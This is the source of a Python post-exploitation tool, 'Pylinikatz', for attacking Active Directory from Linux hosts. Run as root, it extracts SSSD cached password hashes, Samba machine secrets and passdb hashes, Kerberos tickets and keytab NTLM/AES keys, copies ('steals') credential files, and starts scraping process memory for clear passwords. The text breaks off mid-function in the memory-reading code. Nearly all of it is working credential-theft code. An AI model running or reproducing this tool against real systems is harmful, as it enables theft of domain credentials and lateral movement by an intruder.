#!/usr/bin/env python3
# -*- coding: utf-8 -*-
"""
Pylinikatz - post-exploitation tool to attack AD on UNIX (pure Python).

Python rewrite (zero third-party dependencies) of LinikatzV2
(https://github.com/Orange-Cyberdefense/LinikatzV2)
which is itself based on linikatz by Cisco CX Security
(https://github.com/CiscoCXSecurity/linikatz).

Zero third-party dependencies: only the Python 3 standard library is used.
The external helpers of the original (tdbdump, sqlite3, gcore, klist, ktutil,
strings) are replaced by native implementations:

    * TDB1 + LDB (ldb pack v1/v2) parser   -> instead of tdbdump
    * sqlite3 standard library module      -> instead of the sqlite3 CLI
    * /proc/<pid>/maps + /proc/<pid>/mem   -> instead of gcore + strings
    * FILE credential cache parser         -> instead of klist
    * keytab parser                        -> instead of ktutil / klist -K

Must be run as root on a Linux host joined to Active Directory
(SSSD / VAS / Quest / PBIS / Samba / FreeIPA).

It extracts:
    * SHA-512 crypt hashes cached by SSSD for offline logon
    * Kerberos tickets (user, machine, KCM)
    * clear passwords left in RAM by sssd/krb5_child
    * Samba machine secrets (_PASSWORD records)
    * NTLM machine hash and AES-128 / AES-256 machine keys (keytab)

Original code:
    Copyright (c) 2015-2021, Cisco International Ltd (BSD license, see COPYING)
    LinikatzV2 - Orange-Cyberdefense
    Pylinikatz - Python rewrite - 2026

Redistribution and use in source and binary forms, with or without
modification, are permitted provided that the BSD conditions of the original
Cisco linikatz license are met.
"""

import argparse
import glob
import grp
import os
import pwd
import re
import shutil
import stat
import sqlite3
import struct
import subprocess
import sys
import time

# ---------------------------------------------------------------------------
# Output helpers
# ---------------------------------------------------------------------------

NORMAL = "0"
BOLD = "1"

RED = "31"
GREEN = "32"
YELLOW = "33"
BLUE = "34"
PURPLE = "35"
CYAN = "36"
WHITE = "37"

OUTDIR = "pylinikatz"        # set in main()
HASHES_FILE = "hashes.txt"   # set in main()
NO_FILE = False              # set in main()
SAVE_TICKETS = False         # set in main()


def _emit(color, bold, text, stream, newline=True):
    if stream.isatty():
        stream.write("\033[%s;%sm%s\033[m" % (bold, color, text))
    else:
        stream.write(text)
    if newline:
        stream.write("\n")
    stream.flush()


def msg(text, color=WHITE, bold=NORMAL, newline=True):
    """Plain message on stdout (banners, data)."""
    _emit(color, bold, text, sys.stdout, newline)


def msg_info(text):
    """[>] status line on stderr."""
    _emit(CYAN, NORMAL, "[>] " + text, sys.stderr)


def msg_ok(text):
    """[+] highlighted status line on stderr."""
    _emit(GREEN, BOLD, "[+] " + text, sys.stderr)


def msg_sub(text):
    """indented status line on stderr."""
    _emit(CYAN, NORMAL, "       [>] " + text, sys.stderr)


def msg_group(text):
    """[*] group header on stderr."""
    _emit(BLUE, BOLD, "[*] " + text, sys.stderr)


def msg_err(text):
    """[!] error on stderr."""
    _emit(RED, BOLD, "[!] " + text, sys.stderr)


def pair(label, value, color=RED):
    """'Label :<TAB>value' with a colored value, on stdout."""
    if sys.stdout.isatty():
        sys.stdout.write("\033[%s;%sm%s\t\033[m" % (NORMAL, WHITE, label))
        _emit(color, BOLD, value, sys.stdout)
    else:
        sys.stdout.write("%s\t%s\n" % (label, value))
    sys.stdout.flush()


def printable(data, limit=4096):
    """tdbdump-like printable representation of a byte string."""
    out = []
    for byte in data[:limit]:
        if byte == 0x5C:
            out.append("\\\\")
        elif 0x20 <= byte < 0x7F:
            out.append(chr(byte))
        else:
            out.append("\\x%02x" % byte)
    if len(data) > limit:
        out.append("...")
    return "".join(out)


BANNER = r"""
 ____        _ _       _ _         _
|  _ \ _   _| (_)_ __ (_) | ____ _| |_ ____
| |_) | | | | | | '_ \| | |/ / _` | __|_  /
|  __/| |_| | | | | | |   < (_| | |_ / /
|_|    \__, |_|_|_| |_|_|_|\_\__,_|\__/___|
       |___/
"""


def print_banner():
    sys.stdout.write(BANNER + "\n\n")


def section(title, width):
    """Big purple section header, like the original."""
    msg("\t" + "#" * width)
    sys.stdout.write("\t ====  ")
    msg(title, PURPLE, BOLD, newline=False)
    msg("  ====")
    msg("\t  " + "#" * (width - 4))
    sys.stdout.write("\n")


# ---------------------------------------------------------------------------
# TDB1 parser (replacement for tdbdump)
#
# On-disk format, from samba lib/tdb/common/tdb_private.h:
#   header (168 bytes): magic_food[32] | version | hash_size | rwlocks |
#                       recovery_start | sequence_number | magic1_hash |
#                       magic2_hash | feature_flags | mutex_size | reserved[25]
#   freelist head (u32), then hash_size bucket pointers (u32 each)
#   records: next | rec_len | key_len | data_len | full_hash | magic
#            followed by key + data + padding + tailer(u32 = 24 + rec_len)
# All multi-byte integers are stored in the endianness of the creator host.
# ---------------------------------------------------------------------------

TDB_MAGIC_FOOD = b"TDB file\n"
TDB_VERSION = 0x2601196D            # (0x26011967 + 6)
TDB_MAGIC = 0x26011999
TDB_FREE_MAGIC = (~TDB_MAGIC) & 0xFFFFFFFF
TDB_DEAD_MAGIC = 0xFEE1DEAD
TDB_FEATURE_FLAG_MUTEX = 0x00000001
TDB_HEADER_SIZE = 168               # sizeof(struct tdb_header)
TDB_RWLOCKS_ALLOWED = (0, 0xBAD1A51, 0xBAD1A52)


class ParseError(Exception):
    pass


class TdbFile(object):
    """Read-only iterator over the records of a TDB1 file."""

    def __init__(self, path):
        with open(path, "rb") as fh:
            self.raw = fh.read()
        if self.raw[:len(TDB_MAGIC_FOOD)] != TDB_MAGIC_FOOD:
            raise ParseError("not a TDB1 file (bad magic food)")
        self.base = 0
        hdr = self._header_at(0)
        if hdr["feature_flags"] & TDB_FEATURE_FLAG_MUTEX and hdr["mutex_size"]:
            # mutex tdbs store a second header behind the mutex area and all
            # offsets are relative to it
            self.base = hdr["mutex_size"]
            hdr = self._header_at(self.base)
        self.hash_size = hdr["hash_size"]
        self.endian = hdr["endian"]
        if not 0 < self.hash_size <= (1 << 24):
            raise ParseError("invalid hash size %d" % self.hash_size)
        self.data_start = TDB_HEADER_SIZE + (self.hash_size + 1) * 4
        if self.base + self.data_start > len(self.raw):
            raise ParseError("truncated TDB file")

    def _header_at(self, base):
        if base + TDB_HEADER_SIZE > len(self.raw):
            raise ParseError("truncated TDB header")
        le, = struct.unpack_from("<I", self.raw, base + 32)
        be, = struct.unpack_from(">I", self.raw, base + 32)
        if le == TDB_VERSION:
            endian = "<"
        elif be == TDB_VERSION:
            endian = ">"
        else:
            raise ParseError("unsupported TDB version (le=0x%08x be=0x%08x)"
                             % (le, be))

        def rd(delta):
            return struct.unpack_from(endian + "I", self.raw, base + delta)[0]

        rwlocks = rd(40)
        if rwlocks not in TDB_RWLOCKS_ALLOWED:
            raise ParseError("unsupported TDB rwlocks field 0x%08x" % rwlocks)
        return {"hash_size": rd(36), "endian": endian,
                "feature_flags": rd(60), "mutex_size": rd(64)}

    def records(self):
        """Yield (key, data) of every live record, like tdbdump."""
        seen = set()
        bucket_top = self.base + TDB_HEADER_SIZE
        for idx in range(self.hash_size):
            off = bucket_top + 4 * (idx + 1)
            if off + 4 > len(self.raw):
                return
            ptr, = struct.unpack_from(self.endian + "I", self.raw, off)
            while ptr and ptr not in seen:
                seen.add(ptr)
                o = self.base + ptr
                if o < 0 or o + 24 > len(self.raw):
                    break
                (nxt, rec_len, key_len, data_len,
                 _full_hash, magic) = struct.unpack_from(
                     self.endian + "6I", self.raw, o)
                if key_len + data_len > rec_len or \
                        o + 24 + key_len + data_len > len(self.raw):
                    break
                if magic == TDB_MAGIC:
                    koff = o + 24
                    yield (self.raw[koff:koff + key_len],
                           self.raw[koff + key_len:koff + key_len + data_len])
                elif magic in (TDB_FREE_MAGIC, TDB_DEAD_MAGIC):
                    break
                ptr = nxt


# ---------------------------------------------------------------------------
# LDB pack parser (records stored inside .ldb TDB files)
#
# From samba lib/ldb/include/ldb_module.h:
#   LDB_PACKING_FORMAT_NODN = 0x26011966
#   LDB_PACKING_FORMAT      = 0x26011967
#   LDB_PACKING_FORMAT_V2   = 0x26011968
# All integers are little-endian.
# ---------------------------------------------------------------------------

LDB_PACKING_FORMAT_NODN = 0x26011966
LDB_PACKING_FORMAT = 0x26011967
LDB_PACKING_FORMAT_V2 = 0x26011968


class Cursor(object):
    __slots__ = ("buf", "pos")

    def __init__(self, buf, pos=0):
        self.buf = buf
        self.pos = pos

    def _need(self, n):
        if self.pos + n > len(self.buf):
            raise ParseError("out of bounds read")

    def u8(self):
        self._need(1)
        val = self.buf[self.pos]
        self.pos += 1
        return val

    def u16(self, endian="<"):
        self._need(2)
        val, = struct.unpack_from(endian + "H", self.buf, self.pos)
        self.pos += 2
        return val

    def u32(self, endian="<"):
        self._need(4)
        val, = struct.unpack_from(endian + "I", self.buf, self.pos)
        self.pos += 4
        return val

    def i32(self, endian="<"):
        self._need(4)
        val, = struct.unpack_from(endian + "i", self.buf, self.pos)
        self.pos += 4
        return val

    def take(self, n):
        self._need(n)
        val = self.buf[self.pos:self.pos + n]
        self.pos += n
        return val

    def skip(self, n):
        self._need(n)
        self.pos += n

    def cstr(self):
        """Null-terminated string."""
        end = self.buf.find(b"\x00", self.pos)
        if end < 0:
            raise ParseError("unterminated string")
        val = self.buf[self.pos:end]
        self.pos = end + 1
        return val

    def lstr16(self, endian="<"):
        return self.take(self.u16(endian))

    def lstr32(self, endian="<"):
        return self.take(self.u32(endian))


def ldb_unpack(data):
    """Unpack a packed LDB record.

    Returns (dn or None, {attribute_name: [value, ...]}).
    Raises ParseError if the blob is not a packed LDB record.
    """
    cur = Cursor(data)
    fmt = cur.u32()
    num_elements = cur.u32()

    if fmt in (LDB_PACKING_FORMAT, LDB_PACKING_FORMAT_NODN):
        dn = None
        if fmt == LDB_PACKING_FORMAT:
            dn = cur.cstr()
        attrs = {}
        for _ in range(num_elements):
            name = cur.cstr()
            nvals = cur.u32()
            values = []
            for _ in range(nvals):
                ln = cur.u32()
                values.append(cur.take(ln))
                cur.skip(1)                       # null terminator
            attrs[name] = values
        return dn, attrs

    if fmt == LDB_PACKING_FORMAT_V2:
        dn_len = cur.u32()
        dn = cur.take(dn_len)
        cur.skip(1)
        canon_len = cur.u32()
        cur.take(canon_len)
        cur.skip(1)
        section_len = cur.u32()
        values_start = cur.pos + section_len
        elements = []
        for _ in range(num_elements):
            cur.u32()                             # name length (redundant)
            name = cur.cstr()
            nvals = cur.u32()
            width = cur.u8()
            if width not in (1, 2, 4):
                raise ParseError("bad v2 value width %d" % width)
            lengths = []
            for _ in range(nvals):
                if width == 1:
                    lengths.append(cur.u8())
                elif width == 2:
                    lengths.append(cur.u16())
                else:
                    lengths.append(cur.u32())
            elements.append((name, lengths))
        if cur.pos != values_start:
            raise ParseError("v2 attribute/values section mismatch")
        attrs = {}
        for name, lengths in elements:
            values = []
            for ln in lengths:
                values.append(cur.take(ln))
                cur.skip(1)
            attrs[name] = values
        return dn, attrs

    raise ParseError("unknown ldb packing format 0x%08x" % fmt)


# ---------------------------------------------------------------------------
# SSSD cached password hashes (.ldb caches in /var/lib/sss/db)
# ---------------------------------------------------------------------------

# SHA-512 crypt: $6$[rounds=N$]salt(1-16)$86 base64-ish digest chars
SHA512_CRYPT_RE = re.compile(
    rb"\$6\$(?:rounds=\d{1,9}\$)?[./0-9A-Za-z]{1,16}\$[./0-9A-Za-z]{86}")


def account_from_dn(dn):
    """'name=user@domain,cn=users,...' -> 'user@domain'."""
    if not dn:
        return "unknown"
    first = dn.split(",")[0]
    if "=" in first:
        first = first.split("=", 1)[1]
    return first or "unknown"


def extract_sssd_hashes(path):
    """Return [(account, sha512_crypt_hash), ...] from an SSSD cache file."""
    tdb = TdbFile(path)
    results = []
    for key, data in tdb.records():
        if key.startswith(b"@"):              # @INDEX/@ATTRIBUTES/... records
            continue
        try:
            dn_blob, attrs = ldb_unpack(data)
        except Exception:
            continue
        dn = dn_blob.decode("utf-8", "replace") if dn_blob else None
        for name, values in attrs.items():
            if name.lower() != b"cachedpassword":
                continue
            for value in values:
                found = SHA512_CRYPT_RE.search(value)
                if found:
                    results.append((account_from_dn(dn),
                                    found.group(0).decode("ascii")))
    return results


def write_hashes(lines):
    if NO_FILE or not lines:
        return
    try:
        os.makedirs(OUTDIR, exist_ok=True)
        path = os.path.join(OUTDIR, os.path.basename(HASHES_FILE))
        with open(path, "a") as fh:
            for line in lines:
                fh.write(line + "\n")
    except OSError as exc:
        msg_err("cannot write hashes file: %s" % exc)


def dump_sssd_hashes():
    db_files = [f for f in sorted(glob.glob("/var/lib/sss/db/*.ldb"))
                if os.path.isfile(f)]
    if not db_files:
        return
    section("SSSD Hashes Dump", 30)
    for db in db_files:
        print()
        try:
            results = extract_sssd_hashes(db)
        except Exception as exc:
            msg_err("cannot parse %s: %s" % (db, exc))
            continue
        unique = {}
        for account, digest in results:
            unique.setdefault(account, digest)
        if unique:
            msg_ok("%d hashes found in %s" % (len(unique), db))
        else:
            msg_info("No hash found in %s" % db)
        for account, digest in unique.items():
            print()
            pair("Account :", account, YELLOW)
            pair("Hash :", digest, RED)
            print()
            write_hashes(["%s:%s" % (account, digest)])
        if unique:
            msg(" =====> Adding these hashes to the %s file <=====" %
                HASHES_FILE, BLUE, BOLD)
    print()


# ---------------------------------------------------------------------------
# Samba secrets (tdb records containing _PASSWORD) and passdb hashes
# ---------------------------------------------------------------------------

def dump_samba():
    private_dir = "/var/lib/samba/private"
    files = []
    if os.path.isdir(private_dir):
        for root, _dirs, names in os.walk(private_dir):
            files.extend(os.path.join(root, name) for name in names
                         if os.path.isfile(os.path.join(root, name)))
        files.sort()
    passdb = "/var/lib/samba/passdb.tdb"
    if not os.path.isfile(passdb):
        alt = os.path.join(private_dir, "passdb.tdb")
        if os.path.isfile(alt):
            passdb = alt
        else:
            passdb = None

    if not files and passdb is None:
        return
    section("Samba Dump", 24)
    print()

    if files:
        msg_info("Samba machine secrets")
        for path in files:
            try:
                tdb = TdbFile(path)
            except Exception:
                continue                      # not a tdb (ldb text file, ...)
            try:
                for key, data in tdb.records():
                    if b"_PASSWORD" in key or b"_PASSWORD" in data:
                        print('key(%d) = "%s"' % (len(key), printable(key)))
                        print('data(%d) = "%s"'
                              % (len(data), printable(data.rstrip(b"\x00"))))
            except Exception as exc:
                msg_err("error reading %s: %s" % (path, exc))
        print()

    if passdb is not None:
        msg_info("Samba hashes")
        pdbedit = shutil.which("pdbedit")
        if pdbedit:
            cmd = [pdbedit, "-L", "-w"]
            if os.path.isfile("/etc/samba/smb.conf"):
                cmd += ["-s", "/etc/samba/smb.conf"]
            try:
                subprocess.run(cmd)
            except OSError as exc:
                msg_err("cannot run pdbedit: %s" % exc)
        else:
            msg_err("pdbedit is not installed so it is not possible to dump "
                    "samba passdb hashes")
            msg("=> Install it with 'apt install samba'")
        print()


# ---------------------------------------------------------------------------
# VAS (Quest Authentication Services) auth cache - sqlite via stdlib
# ---------------------------------------------------------------------------

VAS_AUTHCACHE = "/var/opt/quest/vas/authcache/vas_auth.vdb"


def dump_vas_hashes(base_dir="/var/opt/quest", authcache=None):
    if authcache is None:
        authcache = VAS_AUTHCACHE
    if not os.path.isdir(base_dir):
        return
    section("VAS Hashes Dump", 29)
    print()
    if not os.path.isfile(authcache):
        msg_info("No VAS authcache found")
        print()
        return
    try:
        uri = "file:%s?mode=ro&immutable=1" % authcache
        connection = sqlite3.connect(uri, uri=True)
        try:
            rows = connection.execute(
                "SELECT krb5pname, sha1hash, legacyHash FROM authcache")
            for row in rows:
                fields = []
                for field in row:
                    if isinstance(field, bytes):
                        fields.append(printable(field))
                    else:
                        fields.append(str(field))
                print(" | ".join(fields))
        finally:
            connection.close()
    except sqlite3.Error as exc:
        msg_err("cannot read VAS authcache: %s" % exc)
    print()


# ---------------------------------------------------------------------------
# FILE credential cache parser (replacement for klist)
#
# From MIT krb5 lib/krb5/ccache/cc_file.c:
#   version (2 bytes BE: 0x0501..0x0504)
#   header (v4 only): fields_len u16 BE, then {tag u16, len u16, value}
#   principal: [nametype u32 if v>1] count u32, realm string, components
#              (v1: count includes the realm)
#   credential: client, server, keyblock(enctype u16 [+u16 v3], len u32, key),
#               4x i32 times, is_skey u8, flags u32, addresses, authdata,
#               ticket, second_ticket
# Integers are native-endian for v1/v2 and big-endian for v3/v4.
# ---------------------------------------------------------------------------

ENCTYPES = {
    1: "des-cbc-crc",
    2: "des-cbc-md4",
    3: "des-cbc-md5",
    4: "des-cbc-raw",
    5: "des3-cbc-md5",
    6: "des3-cbc-raw",
    7: "des3-cbc-sha1",
    8: "dsa-with-sha1-cms",
    9: "md5-with-rsa-cms",
    10: "sha1-with-rsa-cms",
    11: "rc2-cbc-env",
    12: "rsa-encryption-env",
    13: "rsa-es-oaep-env",
    14: "des3-cbc-env",
    16: "des3-cbc-sha1-kd",
    17: "aes128-cts-hmac-sha1-96",
    18: "aes256-cts-hmac-sha1-96",
    19: "aes128-cts-hmac-sha256-128",
    20: "aes256-cts-hmac-sha384-192",
    23: "arcfour-hmac",
    24: "arcfour-hmac-exp",
    25: "camellia128-cts-cmac",
    26: "camellia256-cts-cmac",
}

TICKET_FLAG_LETTERS = (
    (0x40000000, "F"),   # forwardable
    (0x20000000, "f"),   # forwarded
    (0x10000000, "P"),   # proxiable
    (0x08000000, "p"),   # proxied
    (0x04000000, "D"),   # may-postdate
    (0x02000000, "d"),   # postdated
    (0x01000000, "I"),   # invalid
    (0x00800000, "R"),   # renewable
    (0x00400000, "i"),   # initial
    (0x00200000, "A"),   # pre-authent
    (0x00100000, "H"),   # hw-authent
    (0x00080000, "T"),   # transited-policy-checked
    (0x00040000, "O"),   # ok-as-delegate
    (0x00020000, "a"),   # anonymous
)


def enctype_name(enctype):
    return ENCTYPES.get(enctype, "enctype-0x%04x" % enctype)


def ticket_flags_str(flags):
    return "".join(letter for bit, letter in TICKET_FLAG_LETTERS
                   if flags & bit)


def fmt_time(timestamp):
    if not timestamp:
        return "never"
    try:
        return time.strftime("%m/%d/%y %H:%M:%S", time.localtime(timestamp))
    except (OverflowError, OSError, ValueError):
        return "never"


def _parse_ccache_with_endian(raw, endian):
    version = raw[1]
    cur = Cursor(raw, 2)
    u16 = lambda: cur.u16(endian)
    u32 = lambda: cur.u32(endian)
    i32 = lambda: cur.i32(endian)

    if version == 4:
        fields_len = cur.u16(">")
        while fields_len:
            if fields_len < 4:
                raise ParseError("bad ccache v4 header")
            tag = cur.u16(">")
            flen = cur.u16(">")
            cur.skip(flen)
            fields_len -= 4 + flen

    def principal():
        if version > 1:
            u32()                          # name type
        count = u32()
        total = count if version == 1 else count + 1
        parts = [cur.lstr32(endian).decode("utf-8", "replace")
                 for _ in range(total)]
        realm, components = parts[0], parts[1:]
        if components:
            return "/".join(components) + "@" + realm
        return realm

    default_principal = principal()
    creds = []
    while cur.pos < len(raw):
        client = principal()
        server = principal()
        enctype = u16()
        if version == 3:
            u16()                          # enctype repeated in v3
        key = cur.take(u32())
        authtime = i32()
        starttime = i32()
        endtime = i32()
        renew_till = i32()
        is_skey = cur.u8()
        flags = u32()
        addresses = []
        for _ in range(u32()):
            addr_type = u16()
            addresses.append((addr_type, cur.lstr32(endian)))
        for _ in range(u32()):             # authdata (skipped)
            u16()
            cur.lstr32(endian)
        ticket = cur.lstr32(endian)
        cur.lstr32(endian)                 # second ticket
        creds.append({
            "client": client, "server": server, "enctype": enctype,
            "key": key, "authtime": authtime, "starttime": starttime,
            "endtime": endtime, "renew_till": renew_till,
            "is_skey": is_skey, "flags": flags, "addresses": addresses,
            "ticket": ticket,
        })
    return default_principal, creds


def parse_ccache(path):
    """Parse a FILE ccache. Returns (default_principal, [credential, ...])."""
    with open(path, "rb") as fh:
        raw = fh.read()
    if len(raw) < 2 or raw[0] != 5:
        raise ParseError("not a FILE ccache")
    if not 1 <= raw[1] <= 4:
        raise ParseError("bad ccache version %d" % raw[1])
    if raw[1] >= 3:
        return _parse_ccache_with_endian(raw, ">")
    # v1/v2 use the creator's native byte order; try LE then BE
    try:
        return _parse_ccache_with_endian(raw, "<")
    except ParseError:
        return _parse_ccache_with_endian(raw, ">")


def display_ccache(path):
    try:
        default_principal, creds = parse_ccache(path)
    except Exception as exc:
        klist = shutil.which("klist")
        if klist:
            subprocess.run([klist, "-c", path, "-e", "-d", "-f"])
        else:
            msg_err("cannot parse ccache %s: %s" % (path, exc))
        return
    print("Ticket cache: FILE:%s" % path)
    print("Default principal: %s" % default_principal)
    print()
    print("Valid starting       Expires              Service principal")
    for cred in creds:
        if "@X-CACHECONF:" in cred["server"]:
            continue                       # krb5 configuration entries
        valid = cred["starttime"] or cred["authtime"]
        print("%-20s %-20s %s" % (fmt_time(valid), fmt_time(cred["endtime"]),
                                  cred["server"]))
        print("\trenew until %s, Flags: %s"
              % (fmt_time(cred["renew_till"]), ticket_flags_str(cred["flags"])))
        print("\tEtype (skey): %s" % enctype_name(cred["enctype"]))
        if cred["addresses"]:
            addrs = ", ".join("type-%d:%s" % (t, printable(d))
                              for t, d in cred["addresses"])
            print("\tAddresses: %s" % addrs)
    print()


# ---------------------------------------------------------------------------
# Keytab parser (replacement for ktutil / klist -K)
#
# From MIT krb5 lib/krb5/keytab/kt_file.c:
#   version (2 bytes: 05 01 = v1 native order, 05 02 = v2 big-endian)
#   records: s32 length (0 = EOF, negative = zero-filled hole of -length)
#            entry: count u16 (v1: includes realm), realm (u16 len + bytes),
#                   components, [nametype u32 for v2], timestamp u32,
#                   kvno u8, enctype u16, key_len u16, key bytes,
#                   optional u32 kvno when >= 4 bytes remain in the record
#   next record starts at entry_start + length
# ---------------------------------------------------------------------------

def parse_keytab(path):
    """Parse a keytab file. Returns a list of entry dicts."""
    with open(path, "rb") as fh:
        raw = fh.read()
    if len(raw) < 2 or raw[0] != 5:
        raise ParseError("not a keytab file")
    version = raw[1]
    if version == 2:
        endian = ">"                       # v2 is always big-endian
    elif version == 1:
        endian = "<"                       # v1 uses the creator's byte order
    else:
        raise ParseError("bad keytab version %d" % version)
    try:
        return _parse_keytab_with_endian(raw, version, endian)
    except ParseError:
        if version != 1:
            raise
        return _parse_keytab_with_endian(raw, version,
                                         ">" if endian == "<" else "<")


def _parse_keytab_with_endian(raw, version, endian):
    entries = []
    pos = 2
    size_of_file = len(raw)
    while pos + 4 <= size_of_file:
        length, = struct.unpack_from(endian + "i", raw, pos)
        pos += 4
        if length == 0:
            break
        if length < 0:
            pos += -length                  # hole
            continue
        start = pos
        if start + length > size_of_file:
            break
        try:
            cur = Cursor(raw, start)
            count = cur.u16(endian)
            if version == 1:
                count -= 1                  # v1 counts the realm as component
            if count <= 0:
                raise ParseError("bad principal component count")
            realm = cur.lstr16(endian).decode("utf-8", "replace")
            components = [cur.lstr16(endian).decode("utf-8", "replace")
                          for _ in range(count)]
            if version != 1:
                cur.u32(endian)             # principal name type
            timestamp = cur.u32(endian)
            kvno = cur.u8()
            enctype = cur.u16(endian)
            key = cur.take(cur.u16(endian))
            if cur.pos - start + 4 <= length:
                vno32 = cur.u32(endian)
                if vno32:
                    kvno = vno32
        except (ParseError, struct.error):
            pos = start + length
            continue
        principal = "/".join(components) + "@" + realm
        entries.append({"principal": principal, "kvno": kvno,
                        "enctype": enctype, "key": key,
                        "timestamp": timestamp})
        pos = start + length
    return entries


def display_keytab(path):
    try:
        entries = parse_keytab(path)
    except Exception as exc:
        klist = shutil.which("klist")
        if klist:
            subprocess.run([klist, "-t", "-K", "-e", "-k", path])
        else:
            msg_err("cannot parse keytab %s: %s" % (path, exc))
        return
    print("Keytab: %s" % path)
    print("KVNO    Timestamp              Principal"
          "                                        Etype                       Key (hex)")
    for entry in entries:
        print("%-7d %-22s %-44s %-27s %s"
              % (entry["kvno"], fmt_time(entry["timestamp"]),
                 entry["principal"], enctype_name(entry["enctype"]),
                 entry["key"].hex()))
    print()


def keytab_machine_info(entries):
    """(account, domain, ntlm_hex, aes128_hex, aes256_hex) from keytab entries."""
    account = domain = ""
    if entries:
        account, _, domain = entries[0]["principal"].partition("@")

    def find_key(enctype):
        for entry in entries:
            if entry["enctype"] == enctype:
                return entry["key"].hex()
        return ""

    return account, domain, find_key(23), find_key(17), find_key(18)


# ---------------------------------------------------------------------------
# File stealing helpers (used by -c/--conf-files and -k/--kerberos-tickets)
# ---------------------------------------------------------------------------

def ls_l(path):
    """An 'ls -l' style line for a file (what the original prints on steal)."""
    try:
        st = os.lstat(path)
    except OSError:
        return path
    try:
        owner = pwd.getpwuid(st.st_uid).pw_name
    except KeyError:
        owner = str(st.st_uid)
    try:
        group = grp.getgrgid(st.st_gid).gr_name
    except KeyError:
        group = str(st.st_gid)
    mtime = time.strftime("%b %e %H:%M", time.localtime(st.st_mtime))
    return "%s %-2d %-8s %-8s %-10d %s %s" % (
        stat.filemode(st.st_mode), st.st_nlink, owner, group,
        st.st_size, mtime, path)


def steal_file(filename, subdir, show_ls=False):
    """Copy one file into OUTDIR/subdir ('/' in its path replaced by '_')."""
    if not os.path.exists(filename):
        return
    try:
        fullpath = os.path.join(OUTDIR, subdir)
        os.makedirs(fullpath, exist_ok=True)
        stolen = os.path.join(fullpath, filename.replace("/", "_"))
        shutil.copy2(filename, stolen)
        if show_ls:
            msg(ls_l(filename))
    except OSError as exc:
        msg_err("cannot steal %s: %s" % (filename, exc))


def _steal_path(path, subdir, show_ls=False):
    if os.path.isdir(path):
        for root, _dirs, names in os.walk(path):
            for name in sorted(names):
                steal_file(os.path.join(root, name), subdir, show_ls)
    elif os.path.isfile(path):
        steal_file(path, subdir, show_ls)


def steal_paths(paths, subdir, show_ls=False):
    """config_steal / kerberos_steal equivalent: dirs, files and glob patterns."""
    for pattern in paths:
        matches = sorted(glob.glob(pattern))
        if matches:
            for path in matches:
                _steal_path(path, subdir, show_ls)
        else:
            _steal_path(pattern, subdir, show_ls)


# ---------------------------------------------------------------------------
# Kerberos ticket dumps (display + optional -k stealing)
# ---------------------------------------------------------------------------

def dump_machine_tickets():
    if not (os.path.isdir("/var/lib/pbis")
            or os.path.isdir("/var/opt/quest/vas")
            or os.path.isdir("/var/lib/sss/db")):
        return
    section("Kerberos Machine Ticket Dump", 42)
    print()
    if os.path.isdir("/var/lib/sss/db"):
        msg_info("SSSD tickets")
        for path in sorted(glob.glob("/var/lib/sss/db/ccache_*")):
            if os.path.isfile(path):
                display_ccache(path)
                print()
    if SAVE_TICKETS:
        msg("[+] Adding machine kerberos ticket to /kerberos", GREEN)
        steal_paths(["/var/lib/sss/db/ccache_*"], "kerberos_tickets")
    print()
    if os.path.isdir("/var/opt/quest/vas"):
        msg_info("VAS tickets")
        if os.path.isfile("/etc/opt/quest/vas/host.keytab"):
            display_keytab("/etc/opt/quest/vas/host.keytab")
        print()
    if os.path.isdir("/var/lib/pbis"):
        msg_info("PBIS tickets")
        if os.path.isfile("/etc/krb5.keytab"):
            display_keytab("/etc/krb5.keytab")
        for path in sorted(glob.glob("/var/lib/pbis/krb5cc_lsass*")):
            if os.path.isfile(path):
                display_ccache(path)
    print()


def dump_user_tickets():
    tmp_tickets = sorted(p for p in glob.glob("/tmp/krb5*")
                         if os.path.isfile(p))
    if not tmp_tickets and \
            not os.path.isfile("/var/lib/sss/secrets/secrets.ldb"):
        return
    section("Kerberos User Ticket Dump", 39)
    print()
    for path in tmp_tickets:
        msg_info("User Kerberos tickets")
        display_ccache(path)
        print()
    if SAVE_TICKETS:
        msg("[+] Adding user tickets to /kerberos", GREEN)
        steal_paths(["/tmp/krb5*"], "kerberos_tickets")


def dump_kcm_tickets():
    path = "/var/lib/sss/secrets/secrets.ldb"
    if not os.path.isfile(path):
        return
    msg_info("KCM Kerberos tickets")
    try:
        tdb = TdbFile(path)
        for key, data in tdb.records():
            if b"secret" in key or b"secret" in data:
                print('key(%d) = "%s"' % (len(key), printable(key)))
                print('data(%d) = "%s"'
                      % (len(data), printable(data.rstrip(b"\x00"))))
    except Exception as exc:
        msg_err("cannot read %s: %s" % (path, exc))
    msg("[!]You'll need /var/lib/sss/secrets/.secrets.mkey to decrypt this",
        YELLOW, BOLD)
    print()


# ---------------------------------------------------------------------------
# Memory dump (replacement for gcore + strings)
#
# Instead of dumping cores with gcore and running strings on them, we read
# the interesting regions directly from /proc/<pid>/mem following
# /proc/<pid>/maps: anonymous mappings (heap of the threads, mmap'ed data)
# plus the [heap] and [stack] special mappings.
# Strings are extracted with a regex, exactly like 'strings -n 4' does.
# ---------------------------------------------------------------------------

PRINTABLE_STRING_RE = re.compile(rb"[\x20-\x7e]{4,}")
MEM_PASSWD_RE = re.compile(rb"[0-9]{10}_XXXXXX")
MAX_REGION_SIZE = 1 << 30


def msg_in(color, bold, text):
    """stdio_message_in_process: '  <text>' on stdout."""
    _emit(color, bold, "  " + text, sys.stdout)


def msg_in_raw(color, bold, text, newline=False):
    """stdio_message_in_process_raw without trailing newline."""
    _emit(color, bold, "  " + text, sys.stdout, newline)


def process_list(pattern):
    """PIDs whose full command line matches pattern (ps | egrep equivalent)."""
    rx = re.compile(pattern)
    pids = []
    try:
        entries = os.listdir("/proc")
    except OSError:
        return pids
    for entry in entries:
        if not entry.isdigit():
            continue
        pid = int(entry)
        if pid == os.getpid():
            continue
        try:
            with open("/proc/%d/cmdline" % pid, "rb") as fh:
                cmdline = fh.read().replace(b"\x00", b" ")
        except OSError:
            continue
        if not cmdline.strip():
            continue
        if rx.search(cmdline.decode("utf-8", "replace")):
            pids.append(pid)
    return sorted(pids)


def process_comm(pid):
    try:
        with open("/proc/%d/comm" % pid, "rb") as fh:
            return fh.read().strip().decode("utf-8", "replace") or str(pid)
    except OSError:
        return str(pid)


def read_process_memory(pid):
    """Content of the anonymous regions + [heap] + [stack] of a process."""
    chunks = []
    maps_path = "/proc/%d/maps" % pid
    mem_path = "/proc/%d/mem" % pid
    try:
        with open(maps_path) as fh:
            maps = fh.readlines()
    except OSError as exc:
        msg_err("cannot read %s: %s" % (maps_path, exc))
        return chunks
    try:
        mem = open(mem_path, "rb", buffering=0)
    except OSError as exc:
